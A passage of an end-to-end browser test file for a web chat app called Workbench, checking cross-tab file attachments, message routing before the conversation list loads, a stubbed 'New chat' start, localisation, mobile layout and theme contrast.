  await check("a file removed in one tab never comes back from another tab's older list (#1793)", async () => {
    // the review of #1793's flake fix (2026-12-05): a tab whose list predated a removal (or a send)
    // in another wrote it back on its next change, and the removed file went with the next message.
    // A removal is marked for every tab now: judged by a third tab that only reads the stored marks
    // (the remover's own memory proved nothing: the fourth review)
    const two = await ctx.newPage(), three = await ctx.newPage()
    try {
      while (await page.locator('#tray .att .x').count()) await page.click('#tray .att .x')
      await two.goto(base + '#chat')
      await until(() => two.locator('#composer').isVisible())
      await page.setInputFiles('#pick', { name: 'removed-elsewhere.txt', mimeType: 'text/plain', buffer: Buffer.from('gone') })
      await until(async () => (await two.locator('#tray .att.done').count()) === 1)
      const older = await two.evaluate(() => localStorage.getItem('wb-chat-files'))
      if (!older) throw new Error('no shared list')
      await page.click('#tray .att .x')
      await until(async () => (await two.locator('#tray .att').count()) === 0)
      await page.goto('about:blank')  // the remover gone: only the stored marks can tell the third tab (the fifth review)
      await three.goto(base + '#chat')  // opened after the removal: it knows of it only from the stored marks
      await until(() => three.locator('#composer').isVisible())
      await three.evaluate(() => {  // its own handler runs first (added first): once this resolves, it has seen the write
        (window as any).e2eLate = new Promise(ok => addEventListener('storage', e => { if (e.key === 'wb-chat-files' && e.newValue) ok(true) }))
      })
      await two.evaluate((v: string) => localStorage.setItem('wb-chat-files', v), older)  // the late writer, its list from before
      await three.evaluate(() => (window as any).e2eLate)
      await until(async () => (await three.evaluate(() => localStorage.getItem('wb-chat-files'))) === null)
        .catch(async () => { throw new Error('the older list stayed: ' + await three.locator('#tray .att').count() + ' chips in the third tab') })
      if ((await three.locator('#tray .att').count()) !== 0) throw new Error('the removed file came back')
    } finally {
      for (const p of [two, three]) if (!p.isClosed()) await p.close()
      if (page.url() === 'about:blank') { await page.goto(base + '#chat'); await until(() => page.locator('#composer').isVisible()) }
    }
  })
  await check("the same file picked in a second tab is one chip, the second tab's from then on, and goes once (#1793)", async () => {
    // the fourteenth to seventeenth reviews of #1793's flake fix (2026-12-05): skipped for the first
    // tab's copy, the second tab's pick left with the first tab's move; added beside it, the file
    // went twice. The live copy is adopted (an owner mark), with the bytes the second tab holds
    const two = await ctx.newPage()
    const pickSame = (p: any) => p.evaluate(() => {  // the same file: name, size and modification time
      const dt = new DataTransfer()
      dt.items.add(new File(['twin'], 'twin-pick.txt', { type: 'text/plain', lastModified: 1700000000000 }))
      const i = document.getElementById('pick') as HTMLInputElement
      i.files = dt.files; i.dispatchEvent(new Event('change'))
    })
    const picks = (p: any) => p.evaluate(() => JSON.parse(sessionStorage.getItem('wb-chat-picked') || '{}').ids || [])
    try {
      while (await page.locator('#tray .att .x').count()) await page.click('#tray .att .x')
      await two.goto(base + '#chat')
      await until(() => two.locator('#composer').isVisible())
      await pickSame(page)
      await until(async () => (await two.locator('#tray .att.done', { hasText: 'twin-pick.txt' }).count()) === 1)
      const id = await page.evaluate(() => JSON.parse(localStorage.getItem('wb-chat-files') || '[]')[0]?.id)
      await pickSame(two)
      await sleep(300)
      for (const p of [page, two]) if ((await p.locator('#tray .att', { hasText: 'twin-pick.txt' }).count()) !== 1) throw new Error('two chips for one file')
      if (!(await picks(two)).includes(id)) throw new Error("the second tab didn't adopt the copy")
      await until(async () => !(await picks(page)).includes(id))  // the first tab gives it up: its move no longer takes it
      await two.fill('#input', 'the twin, once')
      await two.click('#send')
      await until(() => messages().some(m => m.text === 'the twin, once'))
      const sent = messages().find(m => m.text === 'the twin, once')!
      if ((sent.files || []).length !== 1) throw new Error('sent ' + JSON.stringify(sent.files))
    } finally {
      await two.close()
      while (await page.locator('#tray .att .x').count()) await page.click('#tray .att .x')
    }
  })
  await check("a message refused in one tab and taken back with Edit in another: the file is in both trays, and the tabs stop writing (#1793)", async () => {
    // the fourth review of #1793's flake fix (2026-12-05): the sending tab kept its own marks in
    // memory, so the file Edit put back read as sent there: it dropped it, the other tab put it
    // back, and the two rewrote the list at each other for good
    const two = await ctx.newPage()
    try {
      while (await page.locator('#tray .att .x').count()) await page.click('#tray .att .x')
      await two.goto(base + '#chat')
      await until(() => two.locator('#composer').isVisible())
      await page.setInputFiles('#pick', { name: 'edited-back.txt', mimeType: 'text/plain', buffer: Buffer.from('back') })
      await until(async () => (await page.locator('#tray .att.done').count()) === 1)
      await page.fill('#input', 'z'.repeat(8001))  // past MAX_TEXT: refused
      await page.click('#send')
      const row = two.locator('.row.user.pending', { hasText: 'Not sent' })
      await until(async () => (await row.count()) === 1)
      await row.locator('.meta button', { hasText: 'Edit' }).click()
      for (const p of [page, two]) await until(async () => (await p.locator('#tray .att', { hasText: 'edited-back.txt' }).count()) === 1)
        .catch(async () => { throw new Error('a tray without the file: ' + await p.locator('#tray .att').count()) })
      for (const p of [page, two]) await until(async () => (await p.locator('#tray .att.done', { hasText: 'edited-back.txt' }).count()) === 1)
      const writes = (p: any) => p.evaluate(() => { (window as any).e2eWrites = 0; addEventListener('storage', e => { if (e.key === 'wb-chat-files') (window as any).e2eWrites++ }) })
      await writes(page); await writes(two)
      await page.waitForTimeout(1500)  // a claim that nothing happens: neither tab writes the list again (the other's storage events count)
      const n = (await page.evaluate(() => (window as any).e2eWrites)) + (await two.evaluate(() => (window as any).e2eWrites))
      if (n) throw new Error(`the tabs are still rewriting the list: ${n} writes in 1.5 s`)
      for (const p of [page, two]) if ((await p.locator('#tray .att', { hasText: 'edited-back.txt' }).count()) !== 1) throw new Error('the file left a tray')
    } finally {
      await two.fill('#input', '').catch(() => {})
      if (!two.isClosed()) await two.close()
      await page.fill('#input', '')
      while (await page.locator('#tray .att .x').count()) await page.click('#tray .att .x')
    }
  })
  await check("after a reload, a tab's own file whose bytes are gone says so at once, never 'waiting for the connection' (#1793)", async () => {
    // the reviews of #1793's flake fix (2026-12-05): another tab's file is tried again while the
    // picking tab may still be storing its bytes, and after a reload this tab's own files read as
    // another's (`picked` was memory), so one whose bytes were gone waited for a connection
    // before it said so. This tab's picks outlive its reload now (sessionStorage): one check, refused
    let checks = 0, id = ''
    const logs: string[] = [], note = (m: any) => logs.push(m.type() + ': ' + m.text())
    const count = (r: any) => { if (id && r.method() === 'GET' && r.url().includes('/api/upload/' + encodeURIComponent(id))) checks++ }
    try {
      while (await page.locator('#tray .att .x').count()) await page.click('#tray .att .x')
      // the state itself, set up by hand: this tab's pick, in the list, never uploaded, its bytes
      // nowhere. An upload stopped by a route instead went through in WebKit (its XHR PUT isn't
      // intercepted), so the file was done before the reload
      id = await page.evaluate(() => {
        const id = crypto.randomUUID(), p = JSON.parse(sessionStorage.getItem('wb-chat-picked') || '{}')
        localStorage.setItem('wb-chat-files', JSON.stringify([{ id, name: 'bytes-lost.txt', size: 4, type: 'text/plain', mod: 1, state: 'up', at: Date.now() }]))
        sessionStorage.setItem('wb-chat-picked', JSON.stringify({ tab: p.tab, ids: [...(p.ids || []), id] }))
        return id
      })
      const back = page.url()
      await page.goto('about:blank')  // the old page gone first: every check counted is the new one's
      page.on('request', count); page.on('console', note)
      await page.goto(back)  // a reload of this tab: its sessionStorage stays
      await until(async () => (await page.locator('#tray .att.refused', { hasText: 'bytes-lost.txt' }).count()) === 1)
        .catch(async () => {
          const chip = page.locator('#tray .att', { hasText: 'bytes-lost.txt' }).first()
          const why = await page.evaluate((i: string) => ({ picked: sessionStorage.getItem('wb-chat-picked'), list: localStorage.getItem('wb-chat-files'), has: (sessionStorage.getItem('wb-chat-picked') || '').includes(i) }), id)
          throw new Error(`tray: ${await chip.getAttribute('class')} "${await chip.textContent()}", ${checks} checks, ${JSON.stringify(why)}, console: ${logs.slice(-5).join(' | ')}`)
        })
      const said = await page.locator('#tray .att.refused', { hasText: 'bytes-lost.txt' }).textContent() || ''
      if (!said.includes('no longer on this device')) throw new Error('refused as: ' + said)
      if (checks !== 1) throw new Error(`refused after ${checks} checks, not 1`)
    } finally {
      page.off('request', count); page.off('console', note)
      while (await page.locator('#tray .att .x').count()) await page.click('#tray .att .x')
    }
  })
  await check("a message sent before the list loads, from the view of a conversation that can't take one, goes where the box would send it once the list came (#1795)", async () => {
    // the review of #1795 (2026-12-04): before the server's first state the address's conversation
    // was the destination unseen, so an old link or a push's #t/ to a conversation whose terminal
    // had exited stored the message addressed to it, which the server takes and no host delivers.
    // Held for that state now: with one conversation left, to its listener; with two, the picker
    const procs: ChildProcess[] = [], live = () => { const p = spawn('sleep', ['600'], { stdio: 'ignore' }); procs.push(p); return p.pid! }
    const threadsFile = join(home, 'state/chat/threads.jsonl'), repo = join(home, 'threads-repo')
    mkdirSync(join(repo, '.git'), { recursive: true })
    const open = (id: string, title: string) => appendFileSync(threadsFile, JSON.stringify({ kind: 'open', thread: 'claude:' + id,
      driver: 'claude', session: id, pid: live(), events: live(), cwd: repo, repo, title, ts: Date.now() / 1000 }) + '\n')
    const mine = (text: string) => messages().find(m => m.text === text)
    const early = (text: string) => page.evaluate((t: string) => {  // typed and sent at once, before the list
      if (document.getElementById('threads')?.offsetParent) return 'the list came first'
      const i = document.getElementById('input') as HTMLTextAreaElement
      i.value = t; i.dispatchEvent(new Event('input'))
      ;(document.getElementById('send') as HTMLButtonElement).click()
      return ''
    }, text)
    const oldLink = async () => {  // Alpha's link, opened on a slow load
      await page.evaluate(() => { sessionStorage.setItem('e2e-hold', '1'); history.replaceState(null, '', '#t/claude:e2e-alpha') })
      await page.reload({ waitUntil: 'domcontentloaded' })
    }
    try {
      open('e2e-alpha', 'Alpha work'); open('e2e-beta', 'Beta work')
      wb('chat', 'reply', '--text', 'Alpha asks.', '--thread', 'claude:e2e-alpha')  // listed while its rows are
      for (const p of procs.splice(0, 2)) p.kill()  // Alpha's terminal exited: Beta alone takes a message
      writeFileSync(join(home, 'state/chat/listener.json'), '{}')
      await until(async () => !(await page.locator('body.threaded').count()))
      await oldLink()
      const said = await early('old link, to whoever listens')
      if (said) throw new Error(said)
      await until(() => mine('old link, to whoever listens')).catch(() => { throw new Error('never sent') })
      if (mine('old link, to whoever listens')!.thread) throw new Error('addressed to ' + mine('old link, to whoever listens')!.thread)
      // two that can take one, Alpha listed but not one of them: the picker, nothing sent till chosen
      open('e2e-gamma', 'Gamma work')
      await outboxEmpty()
      await page.evaluate(() => { sessionStorage.removeItem('e2e-hold'); location.hash = 'chat' })
      await until(async () => (await page.locator('#th-list .th').count()) === 4)
      await oldLink()
      const two = await early('old link, which one?')
      if (two) throw new Error(two)
      await until(async () => await page.locator('#th-pick').isVisible())
      if (mine('old link, which one?')) throw new Error('sent before a conversation was chosen: ' + JSON.stringify(mine('old link, which one?')))
      if (await page.locator('#th-pick button[data-thread="claude:e2e-alpha"]').count()) throw new Error('Alpha offered')
      await page.click('#th-pick button[data-thread="claude:e2e-gamma"]')
      await until(() => mine('old link, which one?')?.thread === 'claude:e2e-gamma')
    } finally {
      await page.evaluate(() => sessionStorage.removeItem('e2e-hold'))
      for (const p of procs.splice(0)) p.kill()
      rmSync(threadsFile, { force: true })
      writeFileSync(join(home, 'state/chat/listener.json'), '{}')
      await page.evaluate(() => { location.hash = 'chat' })
    }
    wb('chat', 'reply', '--text', 'Stale links done.')
    await until(async () => (await page.locator('.row.claude .bubble').last().textContent()) === 'Stale links done.')
  })
  await check('New chat, turned on in Settings: a project Workbench knows and a driver, Start, and the headless conversation opens with its first reply (#1713)', async () => {
    // the server again with a fake `claude` first on its PATH (it prints claude -p's JSON result),
    // so a headless turn never runs a real one; the project, a task's of the last 30 days
    const repo = join(home, 'newchat-repo'), t = join(home, 'state/tasks/nc-task'), bin = join(home, 'nc-bin')
    const repo2 = join(home, 'newchat-two'), t2 = join(home, 'state/tasks/nc-two')
    const threadsFile = join(home, 'state/chat/threads.jsonl')
    mkdirSync(join(repo, '.git'), { recursive: true }); mkdirSync(t, { recursive: true }); mkdirSync(bin, { recursive: true })
    writeFileSync(join(t, 'task.json'), JSON.stringify({ name: 'nc-task', repo, created_at: Date.now() / 1000 }))
    writeFileSync(join(t, 'status.json'), JSON.stringify({ phase: 'accepted', updated_at: Date.now() / 1000 }))
    writeFileSync(join(bin, 'claude'), [
      '#!/usr/bin/env python3', 'import json, sys', 'a = sys.argv[1:]',
      'sid = a[a.index("--session-id") + 1] if "--session-id" in a else a[a.index("--resume") + 1]',
      'print(json.dumps({"type": "result", "subtype": "success", "is_error": False, "num_turns": 1, "session_id": sid,',
      '                  "total_cost_usd": 0.02, "result": "New chat: the first reply.", "usage": {}}))', ''].join('\n'))
    chmodSync(join(bin, 'claude'), 0o755)
    const said = () => page.$$eval('#thread .row.claude .bubble', (bs: HTMLElement[]) => bs.map(b => b.textContent))
    try {
      if (await page.locator('#newchat').count()) throw new Error('New chat drawn while off')  // off by default: nothing of it
      await stopServer()
      startServer({ PATH: bin + ':' + (process.env.PATH ?? ''), WB_COMMANDS: join(home, 'commands.json') })
      await until(async () => (await fetch(base)).status > 0)
      // Settings' New chat row, as its click posts it
      const set = await page.evaluate(async () => (await WB.post('/api/settings', { key: 'newchat', value: 'on' })).status)
      if (set !== 200) throw new Error('Settings: ' + set)
      await until(async () => await page.locator('#newchat').isVisible())
      await page.click('#newchat')
      await until(async () => await page.locator('#nc').isVisible() && (await page.inputValue('#nc-repo')) === repo)
      if ((await page.inputValue('#nc-driver')) !== 'claude') throw new Error('driver ' + await page.inputValue('#nc-driver'))
      if (!(await page.locator('#nc-start').isDisabled())) throw new Error('Start with no message')
      await page.fill('#nc-text', 'Start the e2e work.')
      await page.click('#nc-start')
      await until(async () => (await page.evaluate(() => location.hash)).startsWith('#t/claude:') && await page.locator('#nc').isHidden())
      await until(async () => (await said()).join() === 'New chat: the first reply.')
        .catch(async () => { throw new Error('said: ' + (await said()).join()) })
      if ((await page.locator('#thread .row.user .bubble').textContent()) !== 'Start the e2e work.') throw new Error('no first message')
      const id = decodeURIComponent((await page.evaluate(() => location.hash)).slice(3))
      await until(async () => /in the background · \$0\.02/.test(await page.textContent(`#th-list .th[data-thread="${id}"] .th-sub`)))
        .catch(async () => { throw new Error(await page.textContent(`#th-list .th[data-thread="${id}"] .th-sub`)) })
      // #1796 (2026-12-04): a start the server took, its answer lost, then another project and
      // other words: a new request, its own conversation and words, named where it really opened
      // (the first one's id again reopened the first conversation, said "Started in" the other)
      mkdirSync(join(repo2, '.git'), { recursive: true }); mkdirSync(t2, { recursive: true })
      writeFileSync(join(t2, 'task.json'), JSON.stringify({ name: 'nc-two', repo: repo2, created_at: Date.now() / 1000 }))
      writeFileSync(join(t2, 'status.json'), JSON.stringify({ phase: 'accepted', updated_at: Date.now() / 1000 }))
      const lose = () => page.evaluate(() => sessionStorage.setItem('e2e-lose', '/api/thread/new'))  // the server has it; the page never hears
      await lose()
      await page.click('#newchat')
      await until(async () => await page.locator('#nc').isVisible())
      await page.selectOption('#nc-repo', repo)
      await page.fill('#nc-text', 'Alpha, first.')
      await page.click('#nc-start')
      await until(() => messages().some(m => m.text === 'Alpha, first.' && m.repo === repo))
      await until(async () => (await page.textContent('#toast')).includes("didn't answer") && !(await page.locator('#nc-start').isDisabled()))
      await page.selectOption('#nc-repo', repo2)
      await page.fill('#nc-text', 'Beta, instead.')
      await page.click('#nc-start')
      await until(() => messages().some(m => m.text === 'Beta, instead.' && m.repo === repo2))
        .catch(() => { throw new Error(JSON.stringify(messages().slice(-2))) })
      await until(async () => (await page.textContent('#toast')).startsWith('Started in newchat-two: '))
        .catch(async () => { throw new Error(await page.textContent('#toast')) })
      const two = messages().find(m => m.text === 'Beta, instead.')!.thread
      if (two === messages().find(m => m.text === 'Alpha, first.')!.thread) throw new Error('the first conversation reopened')
      await until(async () => (await page.evaluate(() => location.hash)) === '#t/' + two)
      // its review (2026-12-04): the answer lost for a start in a project not first in the list,
      // Cancel and New chat again set the Project select back with no `change`, and Start sent the
      // kept id with the first project: "that cid was another request's". The dialog keeps the
      // project chosen, and Start again is the retry, answered with the conversation it opened
      const first = await page.$eval('#nc-repo option', (x: HTMLOptionElement) => x.value)
      const other = first === repo ? repo2 : repo
      await lose()
      await page.click('#newchat')
      await until(async () => await page.locator('#nc').isVisible())
      await page.selectOption('#nc-repo', other)
      await page.fill('#nc-text', 'Reopened, then Start.')
      await page.click('#nc-start')
      await until(() => messages().some(m => m.text === 'Reopened, then Start.'))
      await until(async () => (await page.textContent('#toast')).includes("didn't answer") && !(await page.locator('#nc-start').isDisabled()))
      await page.click('#nc .nc-cancel')
      await page.click('#newchat')
      await until(async () => await page.locator('#nc').isVisible())
      if ((await page.inputValue('#nc-repo')) !== other) throw new Error('reopened on ' + await page.inputValue('#nc-repo'))
      await page.click('#nc-start')
      const name = other.split('/').pop()
      await until(async () => (await page.textContent('#toast')).startsWith(`Started in ${name}: `))
        .catch(async () => { throw new Error(await page.textContent('#toast')) })
      const sent = messages().filter(m => m.text === 'Reopened, then Start.')
      if (sent.length !== 1 || sent[0].repo !== other) throw new Error(JSON.stringify(sent))
      await until(async () => (await page.evaluate(() => location.hash)) === '#t/' + sent[0].thread)
    } finally {
      await page.evaluate(() => sessionStorage.removeItem('e2e-lose'))
      await page.evaluate(async () => { await WB.post('/api/settings', { key: 'newchat', value: 'off' }) })
      for (const d of [t, repo, t2, repo2, bin, join(home, 'state/chat/headless')]) rmSync(d, { recursive: true, force: true })
      rmSync(threadsFile, { force: true })
      await stopServer()
      startServer()
      await until(async () => (await fetch(base)).status > 0)
      await page.evaluate(() => { location.hash = 'chat' })
    }
    await until(async () => await page.locator('#newchat').isHidden())
    wb('chat', 'reply', '--text', 'New chat done.')
    await until(async () => (await page.locator('.row.claude .bubble').last().textContent()) === 'New chat done.')
  })
  await check('jump-to-newest goes at once for a reader who prefers less motion (#1339)', async () => {
    // #1339 (2026-11-26): the one motion the stylesheet's reduce block can't reach, a smooth
    // scroll of 2.5 s over a long thread
    for (let i = 0; i < 30; i++) wb('chat', 'reply', '--text', `Line ${i} of a long thread.\n\nAnd its second paragraph.`)
    const rc = await browser.newContext({ ...ctxFor(device), reducedMotion: 'reduce', serviceWorkers: 'block' })
    const p = await rc.newPage()
    try {
      await p.goto(base + '#token=' + token)
      await until(async () => (await p.locator('.row.claude .bubble').last().textContent()).includes('Line 29'))
      await p.evaluate(() => { const m = document.getElementById('scroll')!; m.dispatchEvent(new WheelEvent('wheel', { deltaY: -100 })); m.scrollTop = 0 })
      await until(async () => await p.locator('#jump').isVisible())
      const end = await p.evaluate(() => new Promise(r => {
        const m = document.getElementById('scroll')!
        document.getElementById('jump')!.click()
        requestAnimationFrame(() => r(m.scrollHeight - m.scrollTop - m.clientHeight))
      }))
      if (Number(end) > 2) throw new Error(`still ${end} px from the end a frame after the tap`)
    } finally { await rc.close() }
  })
  await finish()

  async function finish() {
    await check('with a catalog installed, a browser in German is served the page in German and one in Arabic right to left (i18n)', async () => {
      // last, the run's other checks done: the catalogs change the build, and an open page reloads.
      // Only what the groundwork itself does (the language served, a few words through t(), the
      // Language row); never a layout, which page work is free to change (the owner, 2026-12-04)
      const dir = join(home, 'i18n')
      mkdirSync(dir, { recursive: true })
      writeFileSync(join(dir, 'de.json'), JSON.stringify(I18N_DE))
      writeFileSync(join(dir, 'ar.json'), JSON.stringify(I18N_AR))
      try {
        for (const [locale, cat, rtl] of [['de-DE', I18N_DE, 'ltr'], ['ar-EG', I18N_AR, 'rtl']] as const) {
          const lc = await browser.newContext({ ...ctxFor(device), locale, serviceWorkers: 'block' })
          try {
            const p = await lc.newPage()
            p.on('pageerror', onError)
            await p.goto(base + '#token=' + token)
            const look = () => p.evaluate(() => ({ lang: document.documentElement.lang, dir: getComputedStyle(document.documentElement).direction,
              text: document.body.textContent || '' }))
            await until(async () => (await look()).text.includes(cat['Settings']))
              .catch(async () => { throw new Error(locale + ': ' + JSON.stringify(await look()).slice(0, 300)) })
            const got = await look()
            if (got.lang !== locale.split('-')[0] || got.dir !== rtl) throw new Error(locale + ': ' + JSON.stringify({ ...got, text: undefined }))
            // a server row's label through t(), and each language named in itself (settings' 10 s cache)
            await p.evaluate(() => { location.hash = 'settings' })
            await until(async () => { const said = (await look()).text; return said.includes(cat['Language']) && said.includes('Deutsch') })
              .catch(async () => { throw new Error(locale + ' Settings: ' + (await look()).text.slice(0, 300)) })
          } finally { await lc.close() }
        }
      } finally { rmSync(dir, { recursive: true, force: true }) }
    })
    await check('no script errors', async () => { if (errors.length) throw new Error(errors.join('; ')) })
    await browser.close()
    await stopServer()
  }

  // The shell (#1284): the nav, the views by the hash, the Chat tab's badge, the nav and the
  // keyboard, window.WB; then each view's own checks (e2e_stats.mts, e2e_settings.mts, e2e_studio.mts, e2e_connect.mts), and the tour's (e2e_tour.mts)
  async function shell() {
    await check(desktop ? 'a left rail of Chat, Stats, Studio, Connect and Settings, the chat a centred column; no gear'
                        : 'five tabs at the foot, Chat, Stats, Studio, Connect and Settings, under the composer; no gear', async () => {
      await goTo('chat')
      if (await page.locator('#gear').count()) throw new Error('the gear is still there')
      const g = await page.evaluate(() => {
        const r = (s: string) => document.querySelector(s)!.getBoundingClientRect().toJSON()
        return { nav: r('#tabbar'), chat: r('#view-chat'), composer: r('#composer'), thread: r('#thread'), w: innerWidth, h: innerHeight,
          tabs: [...document.querySelectorAll<HTMLElement>('#tabbar .tab')].map(b => ({ view: b.dataset.view, label: b.querySelector('.tab-lbl')!.textContent,
            icon: !!b.querySelector('svg'), w: b.getBoundingClientRect().width, current: b.getAttribute('aria-current') })) }
      })
      const say = () => JSON.stringify(g)
      if (g.tabs.map((t: any) => `${t.view}:${t.label}:${t.icon}`).join() !== 'chat:Chat:true,stats:Stats:true,studio:Studio:true,connect:Connect:true,settings:Settings:true') throw new Error(say())
      if (g.tabs.map((t: any) => t.current).join() !== 'page,,,,') throw new Error('the current tab: ' + say())
      const near = (a: number, b: number) => Math.abs(a - b) <= 2
      if (desktop) {
        if (!near(g.nav.left, 0) || !near(g.nav.width, 76) || !near(g.nav.top, 0) || !near(g.nav.height, g.h)) throw new Error('the rail: ' + say())
        if (g.chat.left < g.nav.right - 1) throw new Error('the chat under the rail: ' + say())
        if (g.thread.width > 761 || !near(g.thread.left + g.thread.width / 2, g.chat.left + g.chat.width / 2)) throw new Error('the thread: ' + say())
      } else {
        if (!near(g.nav.left, 0) || !near(g.nav.width, g.w) || !near(g.nav.bottom, g.h) || g.nav.height < 56) throw new Error('the bar: ' + say())
        if (!near(g.composer.bottom, g.nav.top)) throw new Error('the composer is not on the bar: ' + say())
        if (g.tabs.some((t: any) => !near(t.w, g.w / 5))) throw new Error('unequal tabs: ' + say())
      }
    })
    if (desktop) await check('an iPhone held sideways, its notch on the left: the rail takes the inset beside its 76 px, each tab wide enough for its label, and the views pad for it no more (#1413)', async () => {
      // #1413 (2026-11-25): inside a 76 px rail padded 59 px each tab was 16 px wide, its icon past
      // the rail's edge, its label cut to 'C.'. No browser here has a notch: app.css with an
      // iPhone's sideways insets written in for env()
      const css = readFileSync(join(ROOT, 'workbench/chat_static/app.css'), 'utf8')
        .replace(/env\(safe-area-inset-(left|right)\)/g, '59px').replace(/env\(safe-area-inset-bottom\)/g, '21px').replace(/env\(safe-area-inset-top\)/g, '0px')
      const sc = await browser.newContext({ viewport: { width: 844, height: 390 }, serviceWorkers: 'block' })
      await sc.route('**/app.css', (r: any) => r.fulfill({ contentType: 'text/css', body: css }))
      const p = await sc.newPage()
      try {
        await p.goto(base + '#token=' + token)
        await until(async () => await p.evaluate(() => getComputedStyle(document.body).display === 'grid'))
        const g = await p.evaluate(() => ({ rail: document.getElementById('tabbar')!.getBoundingClientRect().right,
          tabs: [...document.querySelectorAll('#tabbar .tab')].map(t => { const l = t.querySelector('.tab-lbl')
            return { w: Math.round(t.getBoundingClientRect().width), cut: l!.scrollWidth > l!.clientWidth, icon: t.querySelector('svg')!.getBoundingClientRect().right } }),
          pads: ['.top', '#thread', '#composer'].map(s => getComputedStyle(document.querySelector(s)!).paddingLeft) }))
        if (g.tabs.some((t: any) => t.w < 44 || t.cut || t.icon > g.rail) || g.pads.join() !== '16px,16px,12px') throw new Error(JSON.stringify(g))
      } finally { await sc.close() }
    })
    if (desktop) await check('a short window has a short header, and with the keyboard up the rail gives its column back (#1339)', async () => {
      // #1339 (2026-11-26): held sideways a phone's thread had 41% of the screen, and none with
      // the keyboard up, the hidden rail's 76 px column still kept
      const sc = await browser.newContext({ viewport: { width: 844, height: 390 }, serviceWorkers: 'block' })
      const p = await sc.newPage()
      try {
        await p.goto(base + '#token=' + token)
        await until(async () => await p.evaluate(() => getComputedStyle(document.body).display === 'grid'))
        const head = await p.evaluate(() => document.querySelector('.top')!.getBoundingClientRect().height)
        if (head > 44) throw new Error(`the header is ${head} px tall`)
        const cols = await p.evaluate(() => { document.body.classList.add('kb-open'); return getComputedStyle(document.body).gridTemplateColumns })
        if (!cols.startsWith('0px')) throw new Error('the columns: ' + cols)
      } finally { await sc.close() }
    })
    await check('the card views\' styles stay out of the chat: a plan card\'s text and code, and the intro\'s code, as before', async () => {
      // the #1284 review: `.view .card p` and `.view code` matched #view-chat, a .view too, and
      // shrank a plan's <p> (its margins 0 and 8px) and code, and the intro's code, to 13px
      const got = await page.evaluate(() => {
        const row = document.createElement('div'); row.className = 'row ask'
        row.innerHTML = '<div class="card"><div class="plan"><p>Plan <code>x</code></p></div></div>'
        document.getElementById('thread')!.append(row)
        const cs = (s: string) => getComputedStyle(row.querySelector(s)!), ip = document.querySelector('#intro p')!
        // the intro's words have no <code> since the unslop pass (2026-12-04): one is put there to measure
        const ic = document.createElement('code'); ic.textContent = 'x'; ip.append(ic)
        const out = { card: cs('.card').fontSize, p: cs('p').fontSize, margins: cs('p').marginTop + ' ' + cs('p').marginBottom,
          code: cs('code').fontSize, intro: getComputedStyle(ip).fontSize, introCode: getComputedStyle(ic).fontSize }
        row.remove(); ic.remove()
        return out
      })
      if (got.p !== got.card || got.margins !== `${got.p} ${got.p}` || got.code !== got.p || got.introCode !== got.intro) throw new Error(JSON.stringify(got))
    })
    await check('the page opens in OpenCode dark: <html data-theme>, its background and the one theme-color meta, as served (#1719)', async () => {
      // #1719 (the owner, 2026-12-03): OpenCode dark by default for every device, written into the
      // served page so the first paint is the theme's; Claude light and Claude dark in Settings
      const got = await page.evaluate(() => ({ theme: document.documentElement.dataset.theme,
        bg: getComputedStyle(document.body).backgroundColor, scheme: getComputedStyle(document.documentElement).colorScheme,
        colors: [...document.querySelectorAll<HTMLMetaElement>('meta[name="theme-color"]')].map(m => m.content) }))
      const served = await (await fetch(base)).text()
      if (got.theme !== 'opencode-dark' || got.bg !== 'rgb(8, 8, 8)' || got.scheme !== 'dark' || got.colors.join() !== '#080808'
        || !served.includes('<html lang="en" data-theme="opencode-dark">')) throw new Error(JSON.stringify(got))
    })
    await check('text drawn green, amber, in the accent or as secondary stands 4.5:1 or more on what is under it, in every theme (#1556, #1560, #1719)', async () => {
      // #1556, #1560 (2026-11-26): in light the task sheet's links (the accent, 2.81:1), the diff's
      // added lines (--ok, 3.72:1) and Stats' state words were drawn in the fills' colours, and the
      // day divider, the about tag, captions and "Changed by" in --faint (2.35:1; 3.29:1 dark).
      // Each as the page draws it, in its own place, so what is under it is the page's, read with
      // its view shown: WebKit kept a hidden view's light colours after the switch to dark
      await page.evaluate(() => {
        const put = (where: string, html: string) => {
          const box = document.createElement('div'); box.innerHTML = html
          box.dataset.e2eProbe = where.startsWith('#view-') ? where.slice(6, where.indexOf(' ')) : 'chat'
          document.querySelector(where)!.append(box)
        }
        put('#ts-body', '<button class="ts-link" data-e2e-text="ts-link">Show the whole diff</button>'
          + '<pre><span class="add" data-e2e-text="diff add">+world</span></pre>'
          + '<details class="ts-full"><summary data-e2e-text="ts-full">The whole diff</summary></details>')
        put('#thread', '<div class="day" data-e2e-text="day">Today</div>'
          + '<div class="row"><span class="about-tag" data-e2e-text="about-tag">About fix</span><div class="meta"><span class="tick" data-e2e-text="tick">✓</span></div></div>'
          + '<div class="shots"><figure><div class="missing" data-e2e-text="shots missing">Expired</div></figure></div>'
          + '<div class="shots-of" data-e2e-text="shots-of">Two screenshots</div>'
          + '<div class="takes"><figure class="take"><span class="take-line" data-e2e-text="take-line">-14 LUFS</span>'
          + '<span class="missing" data-e2e-text="take missing">Gone</span></figure></div>'
          // the waiting line's second sentence on its amber fill: 4.18:1 in Claude light (#1719 review)
          + '<div class="dstate waiting"><span class="dstate-next" data-e2e-text="dstate-next">Answer it in the terminal.</span></div>')
        put('#view-stats .view-in', '<div class="card"><span class="ok" data-e2e-text="stats ok">resident</span>'
          + '<span class="warn" data-e2e-text="stats warn">split</span><span class="claude" data-e2e-text="stats claude">fix-nav</span>'
          + '<p class="st-note" data-e2e-text="st-note">Not updated</p>'
          + '<ul class="st-list"><li><span class="st-mark dim" data-e2e-text="st-mark dim">•</span></li></ul></div>')
        put('#view-settings .view-in', '<div class="card"><p class="small set-changed" data-e2e-text="set-changed">Changed by the web app · just now</p></div>')
      })
      try {
        const names: [string, string][] = [['#ts-back', 'chat'], ['#ts-refresh', 'chat'], ...await page.$$eval('[data-e2e-text]',
          (x: HTMLElement[]) => x.map(e => [`[data-e2e-text="${e.dataset.e2eText}"]`, e.closest<HTMLElement>('[data-e2e-probe]')!.dataset.e2eProbe]))]
        if (names.length !== 19) throw new Error('probes: ' + JSON.stringify(names))
        const low: string[] = []
        // the three themes (#1719), worn as Settings' Theme row wears one: the page's own switch
        for (const scheme of ['opencode-dark', 'claude-light', 'claude-dark']) {
          await page.evaluate((t: string) => WB.theme(t), scheme)
          for (const view of ['chat', 'stats', 'settings']) {
            await goTo(view)
            for (const [sel] of names.filter(([, v]) => v === view)) {
              const got = await page.locator(sel).evaluate(settingsView.textContrast)
              if (got.ratio < 4.5) low.push(`${scheme} ${sel}: ${JSON.stringify(got)}`)
            }
          }
        }
        if (low.length) throw new Error(low.join('; '))
      } finally {
